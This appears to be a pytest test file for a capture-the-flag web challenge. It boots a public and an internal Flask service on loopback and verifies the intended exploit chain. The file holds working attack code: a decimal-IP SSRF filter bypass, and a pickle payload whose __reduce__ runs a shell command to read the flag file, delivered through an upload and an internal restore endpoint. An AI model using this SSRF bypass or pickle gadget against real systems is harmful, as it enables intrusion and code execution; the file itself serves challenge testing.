"""
Automated tests for CODE ORANGE: Leonida Emergency Grid.

Unlike a simple request/response bug, the intended vulnerability is a chain
(SSRF filter bypass -> reaching an internal-only service -> insecure
deserialization there), and it is self-referential: the internal node calls
back out to the public node. That can't be exercised with Flask's test
client alone (it never opens real sockets), so this suite boots both Flask
apps as real threaded servers on loopback ports and drives them with actual
HTTP requests, exactly like a player would.

The flag is never committed to the repo -- it only ever exists on disk once
baked into a build (via the CTF_FLAG build arg / .env in challenge/) or, for
this local test run, written to challenge/flag.txt from the CTF_FLAG
environment variable by the fixture below.

Run with:
    CTF_FLAG='ARC{some_test_flag}' python -m pytest tests/
(falls back to a default test flag if CTF_FLAG is unset)
"""
import os
import pickle
import re
import subprocess
import sys
import threading
import time
from urllib.parse import quote

import pytest
import requests

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
CHALLENGE_DIR = os.path.join(REPO_ROOT, "challenge")
FLAG_PATH = os.path.join(CHALLENGE_DIR, "flag.txt")

sys.path.insert(0, CHALLENGE_DIR)

EXPECTED_FLAG = os.environ.get(
    "CTF_FLAG", "ARC{code_orange_grid_breach_b504e766c4c0b1f5}"
)

BASE_URL = "http://127.0.0.1:5000"
DECIMAL_LOOPBACK = "2130706433"  # 127.0.0.1 as a plain decimal integer


class FlagReader:
    def __reduce__(self):
        return (subprocess.check_output, (["sh", "-c", "cat challenge/flag.txt"],))


def _wait_for(url, timeout=10):
    deadline = time.time() + timeout
    last_exc = None
    while time.time() < deadline:
        try:
            requests.get(url, timeout=0.5)
            return
        except Exception as exc:  # noqa: BLE001
            last_exc = exc
            time.sleep(0.2)
    raise RuntimeError(f"server at {url} never came up: {last_exc}")


@pytest.fixture(scope="module", autouse=True)
def live_servers():
    os.makedirs(CHALLENGE_DIR, exist_ok=True)
    with open(FLAG_PATH, "w") as f:
        f.write(EXPECTED_FLAG + "\n")

    import app as app_module
    import internal_service

    t_internal = threading.Thread(
        target=lambda: internal_service.app.run(
            host="127.0.0.1", port=8500, use_reloader=False, threaded=True
        ),
        daemon=True,
    )
    t_public = threading.Thread(
        target=lambda: app_module.app.run(
            host="127.0.0.1", port=5000, use_reloader=False, threaded=True
        ),
        daemon=True,
    )
    t_internal.start()
    t_public.start()

    _wait_for("http://127.0.0.1:8500/internal/status")
    _wait_for(f"{BASE_URL}/healthz")

    try:
        yield
    finally:
        if os.path.exists(FLAG_PATH):
            os.remove(FLAG_PATH)
        uploads_dir = os.path.join(CHALLENGE_DIR, "uploads")
        if os.path.isdir(uploads_dir):
            for name in os.listdir(uploads_dir):
                os.remove(os.path.join(uploads_dir, name))


def test_home_page_loads():
    resp = requests.get(f"{BASE_URL}/")
    assert resp.status_code == 200
    assert b"HURRICANE ANNETTE" in resp.content


def test_diagnostics_hints_present_but_no_flag():
    resp = requests.get(f"{BASE_URL}/diagnostics")
    assert resp.status_code == 200
    assert b"alert-sync" in resp.content
    assert EXPECTED_FLAG.encode() not in resp.content


def test_radar_fetch_blocks_literal_loopback():
    resp = requests.get(f"{BASE_URL}/radar/fetch", params={"url": "http://127.0.0.1:8500/internal/status"})
    assert resp.status_code == 403


def test_radar_fetch_blocks_localhost_literal():
    resp = requests.get(f"{BASE_URL}/radar/fetch", params={"url": "http://localhost:8500/internal/status"})
    assert resp.status_code == 403


def test_internal_service_not_reachable_directly_signals_isolation():
    # This test documents the intended isolation model: in the real Docker
    # deployment, port 8500 is never published, so an external player can
    # only be reaching it here because this test runs the services directly
    # on loopback. The SSRF bypass test below is what actually matters.
    resp = requests.get("http://127.0.0.1:8500/internal/status")
    assert resp.status_code == 200
    assert "alert-sync" in resp.text


def test_decimal_loopback_bypasses_naive_filter():
    url = f"http://{DECIMAL_LOOPBACK}:8500/internal/status"
    resp = requests.get(f"{BASE_URL}/radar/fetch", params={"url": url})
    assert resp.status_code == 200
    assert "alert-sync" in resp.text


def test_report_upload_serves_raw_bytes_back():
    payload = b"\x80\x04raw-bytes-marker"
    resp = requests.post(
        f"{BASE_URL}/report",
        files={"photo": ("evidence.jpg", payload, "application/octet-stream")},
    )
    assert resp.status_code == 200
    match = re.search(r"/uploads/([A-Za-z0-9_.\-]+)", resp.text)
    assert match
    fetched = requests.get(f"{BASE_URL}/uploads/{match.group(1)}")
    assert fetched.content == payload


def test_full_ssrf_to_deserialization_chain_recovers_flag():
    payload = pickle.dumps(FlagReader())
    upload = requests.post(
        f"{BASE_URL}/report",
        files={"photo": ("report.jpg", payload, "application/octet-stream")},
    )
    assert upload.status_code == 200
    match = re.search(r"/uploads/([A-Za-z0-9_.\-]+)", upload.text)
    assert match
    uploaded_name = match.group(1)

    inner_source = f"http://{DECIMAL_LOOPBACK}:5000/uploads/{uploaded_name}"
    internal_url = (
        f"http://{DECIMAL_LOOPBACK}:8500/internal/restore"
        f"?source={quote(inner_source, safe='')}"
    )

    resp = requests.get(f"{BASE_URL}/radar/fetch", params={"url": internal_url}, timeout=15)
    assert resp.status_code == 200
    assert EXPECTED_FLAG in resp.text
